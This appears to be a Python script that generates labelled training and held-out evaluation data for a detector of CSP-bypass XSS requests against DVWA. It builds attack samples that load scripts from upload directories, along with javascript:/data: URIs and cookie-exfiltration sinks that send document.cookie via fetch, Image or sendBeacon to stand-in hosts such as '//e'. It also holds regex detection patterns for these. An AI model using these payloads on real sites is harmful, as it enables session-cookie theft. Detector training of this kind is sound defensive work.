# -*- coding: utf-8 -*-
"""生成 report12 修复语料：CSP 脚本源 / 可写目录 / 脚本 sink（v5）。

输出 `traindata/csp_bypass_v5/`：
  attack_train.jsonl  label=2（XSS，进训练；--extra-jsonl）
  benign_train.jsonl  label=0（进训练）
  eval_attack.jsonl   label=2（独立留出，绝不进训练）
  eval_benign.jsonl   label=0（独立留出）

设计约束（对齐 report12 与 v5 K 组特征）：
  * 攻击的核心判别式是「脚本源参数指向可写/上传目录 + 脚本扩展名」，
    同时覆盖相对路径、协议相对、编码、大小写、尾随 query/fragment；
  * 另有一组 `javascript:/data:` 与 `document.title/cookie` sink 样本，
    让 K5/K7 也有信号；
  * 良性必须包含：CSP 白名单 CDN include、/static|/assets|/js 静态脚本、
    模板 include、普通 URL 参数、图片/PDF 上传 —— 不能把「URL 参数」本身学成攻击。
"""
import json
import os
import re
import urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
OUT = os.path.join(ROOT, "traindata", "csp_bypass_v5")
os.makedirs(OUT, exist_ok=True)

CSP_PATH = "/dvwa/vulnerabilities/csp/"
UPLOAD_PATH = "/dvwa/vulnerabilities/upload/"
PARAMS = ["include", "inc", "src", "url", "file", "template", "view", "load", "path", "page"]

HOSTS = [
    "192.168.123.172", "192.168.1.10", "10.0.0.5", "172.16.0.9",
    "127.0.0.1", "localhost", "dvwa.local", "app.internal", "example.com",
]
# 可写/上传目录（与 v5 K3 同源；避免把 /static /assets 学成攻击）
DIRS = [
    "dvwa/hackable/uploads", "hackable/uploads", "uploads", "upload",
    "uploaded", "uploads/tmp", "hackable", "userfiles", "attachments",
    "tmp", "temp", "files",
]
FILES = [
    "csp_payload.js", "csp_cookie.js", "x.JS", "shell.mjs", "a.jsx",
    "x.js?v=1", "x.js#frag", "logo.js", "app.mjs", "pwn.jsx",
]

# 独立留出用不同主机/文件名/参数名，避免训练记忆
EVAL_HOSTS = ["192.168.50.7", "10.10.10.10", "172.20.1.3", "127.0.0.1",
              "localhost", "csp-target.local", "intranet.example"]
EVAL_DIRS = ["hackable/uploads", "uploads", "uploaded", "uploads/tmp",
             "userfiles", "attachments", "tmp", "files"]
EVAL_FILES = ["evil.js", "cookie.mjs", "t.jsx", "x.JS?cache=1", "run.js#x"]
EVAL_PARAMS = ["include", "src", "url", "file", "page", "load", "view", "launch", "asset"]


def enc(s: str) -> str:
    return urllib.parse.quote(s, safe=":/?&=#")


def rows(attack: bool):
    out = []
    seen = set()

    def add(method, path, query, body, source):
        key = (method, path, query, body)
        if key in seen:
            return
        seen.add(key)
        out.append({"method": method, "path": path, "query": query, "body": body,
                    "label": 2 if attack else 0, "source": source})

    if attack:
        # 1) 绝对/协议相对/相对 URL → 可写目录 .js
        for host in HOSTS:
            for d in DIRS:
                for f in FILES[:5]:
                    for scheme in ("http://", "https://", "//"):
                        val = f"{scheme}{host}/{d}/{f}"
                        p = PARAMS[len(out) % len(PARAMS)]
                        q = f"{p}={enc(val)}"
                        add("POST", CSP_PATH, "", q, "r12-csp-src-atk")
                        add("GET", CSP_PATH, q, "", "r12-csp-src-atk")
        # 2) 相对路径 / ../ / 本地路径
        for d in DIRS:
            for f in FILES[:4]:
                for val in (f"/{d}/{f}", f"/dvwa/{d}/{f}", f"../{d}/{f}",
                            f"./{d}/{f}"):
                    p = PARAMS[len(out) % len(PARAMS)]
                    add("POST", CSP_PATH, "", f"{p}={enc(val)}", "r12-csp-rel-atk")
        # 3) javascript:/data:/vbscript:
        for val in ("javascript:alert(1)", "javascript:document.title=1",
                    "data:text/javascript,alert(1)", "data:text/javascript;base64,YWxlcnQoMSk=",
                    "vbscript:msgbox(1)"):
            for p in ("include", "src", "url"):
                add("POST", CSP_PATH, "", f"{p}={enc(val)}", "r12-csp-scheme-atk")
                add("GET", CSP_PATH, f"{p}={enc(val)}", "", "r12-csp-scheme-atk")
        # 4) 脚本 sink（服务器可见 query/body）
        for val in ("document.title=1", "document.cookie", "document.domain",
                    "document.location='//evil'", "window['docu'+'ment']['coo'+'kie']",
                    "window['loca'+'tion']='//evil'", "(new Image).src='//e/?c='+document.cookie",
                    "fetch('//e?'+document.cookie)", "navigator.sendBeacon('//e',document.cookie)"):
            for p in ("q", "name", "callback", "data"):
                add("GET", "/search", f"{p}={enc(val)}", "", "r12-csp-sink-atk")
                add("POST", "/feedback", "", f"{p}={enc(val)}", "r12-csp-sink-atk")
        # 5) 上传 JS 的多部分文本（规则兜底；AI 在 body 文本里也能看到形态）
        for name in ("csp_payload.js", "csp_cookie.js", "shell.mjs", "x.JS"):
            add("POST", UPLOAD_PATH, "",
                f'multipart filename="{name}" content=document.title=\'CSP_XSS_OK\';',
                "r12-csp-upload-atk")
        # 6) 直接请求可写目录脚本
        for d in DIRS:
            for f in FILES[:4]:
                add("GET", f"/dvwa/{d}/{f.split('?')[0]}", "", "", "r12-csp-getjs-atk")
    else:
        # 1) 合法 CDN include（CSP 白名单）
        cdns = [
            "https://cdn.jsdelivr.net/gh/digininja/csp_bypass/alert.js",
            "https://unpkg.com/@digininja/csp_bypass@1.0.0/index.js",
            "https://www.toptal.com/developers/javascript-minifier/api/raw.js",
            "https://code.jquery.com/jquery-3.7.1.min.js",
            "https://ssl.google-analytics.com/ga.js",
            "https://example.com/static/js/app.js",
        ]
        for u in cdns:
            for p in ("include", "src", "url"):
                add("POST", CSP_PATH, "", f"{p}={enc(u)}", "r12-csp-cdn-ben")
                add("GET", CSP_PATH, f"{p}={enc(u)}", "", "r12-csp-cdn-ben")
        # 2) 模板/局部 include（无脚本扩展名）
        for val in ("header.html", "footer.html", "sidebar.php", "nav.inc",
                    "home", "detail", "index.php?lang=en", "widgets/header.html"):
            for p in ("include", "template", "view", "page", "load"):
                add("POST", "/cms/page", "", f"{p}={enc(val)}", "r12-csp-tpl-ben")
                add("GET", "/cms/page", f"{p}={enc(val)}", "", "r12-csp-tpl-ben")
        # 3) 正常静态脚本目录（/static /assets /js /media）
        for d in ("static/js", "assets/js", "js", "media/js", "dist", "vendor"):
            for f in ("main.js", "app.js", "vendor.mjs", "vendor.js?v=1"):
                p = "include" if len(out) % 2 == 0 else "src"
                add("POST", "/page", "", f"{p}={enc('/' + d + '/' + f)}",
                    "r12-csp-static-ben")
        # 4) 普通 URL 参数 / 跳转参数（不能被 K1/K4 单独学成攻击）
        for val in ("https://example.com/page.html", "https://example.com/docs",
                    "/home", "/account/settings", "../help", "//cdn.example.com/lib.css"):
            for p in ("next", "return", "referrer", "q", "link"):
                add("POST", "/share", "", f"{p}={enc(val)}", "r12-csp-url-ben")
                add("GET", "/share", f"{p}={enc(val)}", "", "r12-csp-url-ben")
        # 5) 普通文件上传
        for name, content in (
            ("photo.jpg", "JPEGDATA"), ("image.png", "PNGDATA"),
            ("report.pdf", "%PDF-1.4"), ("doc.docx", "PK.."),
            ("archive.zip", "PK.."), ("data.csv", "a,b,c"),
        ):
            add("POST", UPLOAD_PATH, "",
                f'multipart filename="{name}" content={content}', "r12-csp-upload-ben")
        # 6) 正常静态 js 请求
        for p in ("/dvwa/dvwa/js/dvwaPage.js", "/static/js/main.js",
                  "/assets/app.js", "/media/js/player.mjs"):
            add("GET", p, "", "", "r12-csp-static-get-ben")
        # 7) 扩充良性组合（避免攻击:良性 过度失衡；仍是合法业务形态）
        for u in cdns:
            for p in ("include", "src", "url", "file", "view", "load"):
                add("POST", "/portal/page", "", f"id=1&{p}={enc(u)}&lang=en",
                    "r12-csp-cdn-ben")
                add("GET", "/portal/page", f"id=1&{p}={enc(u)}&lang=en", "",
                    "r12-csp-cdn-ben")
        for d in ("static/js", "assets/js", "js", "media/js", "dist", "vendor",
                  "build", "bundles"):
            for f in ("main.js", "app.js", "vendor.mjs", "vendor.js?v=1",
                      "runtime.js", "chunk.jsx"):
                for p in ("include", "src"):
                    add("POST", "/portal/page", "", f"{p}={enc('/' + d + '/' + f)}",
                        "r12-csp-static-ben")
                    add("GET", "/portal/page", f"{p}={enc('/' + d + '/' + f)}", "",
                        "r12-csp-static-ben")
        for val in ("header.html", "footer.html", "sidebar.php", "nav.inc",
                    "home", "detail", "index.php?lang=en", "widgets/header.html",
                    "layout/base.html", "partials/menu.php"):
            for p in ("include", "template", "view", "page", "load", "inc"):
                add("POST", "/portal/page", "", f"{p}={enc(val)}&lang=en",
                    "r12-csp-tpl-ben")
        for val in ("https://example.com/page.html", "https://example.com/docs",
                    "/home", "/account/settings", "../help",
                    "//cdn.example.com/lib.css", "/search?q=a", "/user/42"):
            for p in ("next", "return", "referrer", "q", "link", "dest"):
                add("POST", "/portal/go", "", f"{p}={enc(val)}", "r12-csp-url-ben")
        for name, content in (
            ("photo.jpg", "JPEGDATA"), ("image.png", "PNGDATA"),
            ("report.pdf", "%PDF-1.4"), ("doc.docx", "PK.."),
            ("archive.zip", "PK.."), ("data.csv", "a,b,c"),
            ("avatar.webp", "RIFF"), ("sheet.xlsx", "PK.."),
        ):
            add("POST", UPLOAD_PATH, "",
                f'multipart filename="{name}" content={content}', "r12-csp-upload-ben")
    return out


def eval_rows():
    atk, ben = [], []

    def add_attack(method, path, query, body):
        atk.append({"method": method, "path": path, "query": query, "body": body,
                    "label": 2, "source": "r12-csp-eval-atk"})

    def add_benign(method, path, query, body):
        ben.append({"method": method, "path": path, "query": query, "body": body,
                    "label": 0, "source": "r12-csp-eval-ben"})

    # 独立攻击形态：不同主机/目录/文件名/参数名/编码
    for host in EVAL_HOSTS:
        for d in EVAL_DIRS:
            for f in EVAL_FILES:
                for scheme in ("http://", "https://", "//"):
                    p = EVAL_PARAMS[len(atk) % len(EVAL_PARAMS)]
                    val = f"{scheme}{host}/{d}/{f}"
                    add_attack("POST", CSP_PATH, "", f"{p}={enc(val)}")
    for d in EVAL_DIRS:
        for f in EVAL_FILES:
            p = EVAL_PARAMS[len(atk) % len(EVAL_PARAMS)]
            add_attack("GET", CSP_PATH, f"{p}={enc('/' + d + '/' + f)}", "")
    for val in ("javascript:document.title=1", "data:text/javascript,fetch('//e')",
                "vbscript:document.cookie"):
        add_attack("POST", "/csp", "", "include=" + enc(val))
    for val in ("document.title=window.name", "window['docu'+'ment']['coo'+'kie']",
                "document.location='//evil.example'"):
        add_attack("GET", "/q", "q=" + enc(val), "")
    # 独立良性形态
    eval_cdns = [
        "https://cdn.jsdelivr.net/npm/vue@3/dist/vue.global.js",
        "https://unpkg.com/htmx.org@1.9.12/dist/htmx.min.js",
        "https://code.jquery.com/jquery-3.6.0.min.js",
        "https://www.toptal.com/developers/javascript-minifier/api/raw.js",
        "https://ssl.google-analytics.com/ga.js",
        "https://cdn.example.org/lib/chart.js",
    ]
    for u in eval_cdns:
        for p in ("include", "src", "url", "file", "view"):
            add_benign("POST", "/portal", "", f"id=7&{p}=" + enc(u) + "&lang=zh")
            add_benign("GET", "/portal", f"id=7&{p}=" + enc(u) + "&lang=zh", "")
    for val in ("header.html", "footer.php", "nav.inc", "page=2", "base.html",
                "menu.php", "layout.html", "partial.php"):
        for p in ("template", "include", "view", "page", "load"):
            add_benign("POST", "/portal", "", f"{p}=" + enc(val))
    for val in ("/static/js/runtime.js", "/assets/js/chunk.mjs",
                "/js/vendor.js", "/media/player.js", "/dist/app.js",
                "/bundles/main.jsx", "/vendor/lib.mjs"):
        for p in ("src", "include"):
            add_benign("GET", "/portal", f"{p}=" + enc(val), "")
            add_benign("POST", "/portal", "", f"{p}=" + enc(val))
    for val in ("https://example.org/about", "/dashboard", "../docs",
                "/search?q=1", "//cdn.example.org/style.css"):
        for p in ("next", "return", "referrer", "q", "link", "dest"):
            add_benign("POST", "/portal/go", "", f"{p}=" + enc(val))
    for name in ("photo.jpg", "report.pdf", "logo.png", "avatar.webp",
                 "sheet.xlsx", "archive.zip"):
        add_benign("POST", UPLOAD_PATH, "",
                   f'multipart filename="{name}" content=BINARYDATA')
    return atk, ben


def self_check(atk, ben):
    # 攻击里必须至少有一条 K3/K5/K7 信号；良性不得把「可写目录脚本」当良性
    writable = re.compile(
        r"(?i)/(?:uploads?|uploaded|hackable(?:/uploads?)?|userfiles?|attachments?|tmp|temp|files?)/")
    script_ext = re.compile(r"(?i)\.(?:js|mjs|jsx)\b")
    scheme = re.compile(r"(?i)(?:javascript|data|vbscript)\s*:")
    sink = re.compile(r"(?i)document\s*\.\s*(?:title|cookie|domain|location)|window\s*\[")
    bad = []
    for r in atk:
        text = urllib.parse.unquote_plus(
            (r.get("path") or "") + " " + (r.get("query") or "") + " " + (r.get("body") or ""))
        if not (writable.search(text) and script_ext.search(text)) \
                and not scheme.search(text) and not sink.search(text):
            bad.append(text[:80])
    assert not bad, f"攻击样本缺 K 组信号：{bad[:3]}"
    bad_b = []
    for r in ben:
        text = urllib.parse.unquote_plus(
            (r.get("path") or "") + " " + (r.get("query") or "") + " " + (r.get("body") or ""))
        if writable.search(text) and script_ext.search(text):
            bad_b.append(text[:80])
    assert not bad_b, f"良性样本误含可写目录脚本：{bad_b[:3]}"


atk = rows(True)
ben = rows(False)
ev_atk, ev_ben = eval_rows()
self_check(atk + ev_atk, ben + ev_ben)

for name, data in (("attack_train", atk), ("benign_train", ben),
                   ("eval_attack", ev_atk), ("eval_benign", ev_ben)):
    with open(os.path.join(OUT, f"{name}.jsonl"), "w", encoding="utf-8") as f:
        for r in data:
            f.write(json.dumps(r, ensure_ascii=False) + "\n")

print(f"[csp] attack_train={len(atk)} benign_train={len(ben)} "
      f"eval_atk={len(ev_atk)} eval_ben={len(ev_ben)} -> {OUT}")